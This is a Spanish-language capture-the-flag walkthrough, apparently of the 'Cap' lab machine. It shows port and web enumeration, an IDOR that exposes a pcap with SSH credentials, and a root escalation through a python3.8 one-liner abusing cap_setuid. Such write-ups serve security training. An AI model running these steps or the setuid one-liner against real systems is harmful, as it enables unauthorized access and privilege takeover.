### 1. Reconocimiento

##### 1.1 Enumeración de puertos

Iniciamos escaneando los puertos de la máquina objetivo en busca de vectores y superficie de ataque.

```bash
# rustscan para escanear los puertos del objetivo
rustscan -a $target  --ulimit 5000 -g > scan.txt

# guardamos la salida en la variable ports
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

Una vez identificados los puertos abiertos, hacemos un escaneo más detallado para enumerar información sobre dichos puertos:

```bash
nmap -p$ports -sSVC -oN scan2.txt $target -vvv --min-rate 5000

PORT   STATE SERVICE REASON         VERSION
21/tcp open  ftp     syn-ack ttl 63 vsftpd 3.0.3
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC2vrva1a+HtV5SnbxxtZSs+D8/EXPL2wiqOUG2ngq9zaPlF6cuLX3P2QYvGfh5bcAIVjIqNUmmc1eSHVxtbmNEQjyJdjZOP4i2IfX/RZUA18dWTfEWlNaoVDGBsc8zunvFk3nkyaynnXmlH7n3BLb1nRNyxtouW+q7VzhA6YK3ziOD6tXT7MMnDU7CfG1PfMqdU297OVP35BODg1gZawthjxMi5i5R1g3nyODudFoWaHu9GZ3D/dSQbMAxsly98L1Wr6YJ6M6xfqDurgOAl9i6TZ4zx93c/h1MO+mKH7EobPR/ZWrFGLeVFZbB6jYEflCty8W8Dwr7HOdF1gULr+Mj+BcykLlzPoEhD7YqjRBm8SHdicPP1huq+/3tN7Q/IOf68NNJDdeq6QuGKh1CKqloT/+QZzZcJRubxULUg8YLGsYUHd1umySv4cHHEXRl7vcZJst78eBqnYUtN3MweQr4ga1kQP4YZK5qUQCTPPmrKMa9NPh1sjHSdS8IwiH12V0=
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDqG/RCH23t5Pr9sw6dCqvySMHEjxwCfMzBDypoNIMIa8iKYAe84s/X7vDbA9T/vtGDYzS+fw8I5MAGpX8deeKI=
|   256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPbLTiQl+6W0EOi8vS+sByUiZdBsuz0v/7zITtSuaTFH
80/tcp open  http    syn-ack ttl 63 Gunicorn
| http-methods: 
|_  Supported Methods: HEAD GET OPTIONS
|_http-server-header: gunicorn
|_http-title: Security Dashboard
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

##### 1.2 Enumeración de FTP

Observamos en la salida del escaneo que el puerto FTP está abierto. Vamos a investigar si existen exploits públicos para la versión de FTP que corre la máquina objetivo:

```
searchsploit vsftpd 3.0.3

vsftpd 3.0.3 - Remote Denial of Service    | multiple/remote/49719.py
```

El único exploit para esa versión es un DoS remoto. Ahora vamos a intentar acceder con el usuario anonymous:

```
ftp $target                                                                                                                         
Connected to 10.129.113.104.
220 (vsFTPd 3.0.3)
Name (10.129.113.104:bda): anonymous
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed.
```

Tampoco nos permitió acceder, por lo que no hay entrada por medio del FTP.

##### 1.3 Enumeración de HTTP

El siguiente servicio a evaluar será el puerto **80/TCP**, que corre como servicio HTTP. Intentamos buscar exploits públicos:

```
searchsploit gunicorn  
          
Exploits: No Results
Shellcodes: No Results
```

Sin resultados. Vamos a enumerar los directorios de la aplicación web:

```
ffuf -ic -u http://$target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -mc 200,302

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.113.104/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,302
________________________________________________

                        [Status: 200, Size: 19386, Words: 8716, Lines: 389, Duration: 117ms]
data                    [Status: 302, Size: 208, Words: 21, Lines: 4, Duration: 126ms]
ip                      [Status: 200, Size: 17456, Words: 7275, Lines: 355, Duration: 124ms]
netstat                 [Status: 200, Size: 32613, Words: 15646, Lines: 488, Duration: 125ms]
capture                 [Status: 302, Size: 220, Words: 21, Lines: 4, Duration: 5171ms]
:: Progress: [87650/87650] :: Job [1/1] :: 355 req/sec :: Duration: [0:04:21] :: Errors: 0 ::
```

Observamos que tenemos 3 directorios. Al acceder al directorio **capture** observamos en la URL un valor numérico.

### 2. Explotación

##### 2.1 IDOR

Al cambiar el valor numérico a 0 observamos que el valor de los paquetes ya no está en 0, lo cual nos indica que ese archivo **.pcap** contiene tráfico.

Acabamos de explotar una vulnerabilidad llamada IDOR (**Insecure Direct Object Reference**).

<img src="/budahacksecurity/uploads/md_images/cap/cap1.png" style="max-width:100%; border-radius:8px;">

Al analizar el archivo **0.pcap** encontramos el usuario y la contraseña. Ahora podemos conectarnos por SSH:

<img src="/budahacksecurity/uploads/md_images/cap/cap2.png" style="max-width:100%; border-radius:8px;">

### 3. Post-explotación

##### 3.1 Escalada de privilegios

Enumerando el sistema me encontré con una capability con permisos excesivos, la cual vamos a aprovechar para saltar del usuario nathan al usuario root:

```
getcap -r / 2>/dev/null

/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

Podemos observar que el binario de python3.8 tiene las siguientes capacidades:

1. cap_setuid: esta capacidad nos permite cambiar el ID de cualquier usuario, incluyendo el ID de root.

Con esta capacidad vamos a cambiar nuestro ID por el ID de root:

```
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash -p")'
```

<img src="/budahacksecurity/uploads/md_images/cap/cap3.png" style="max-width:100%; border-radius:8px;">
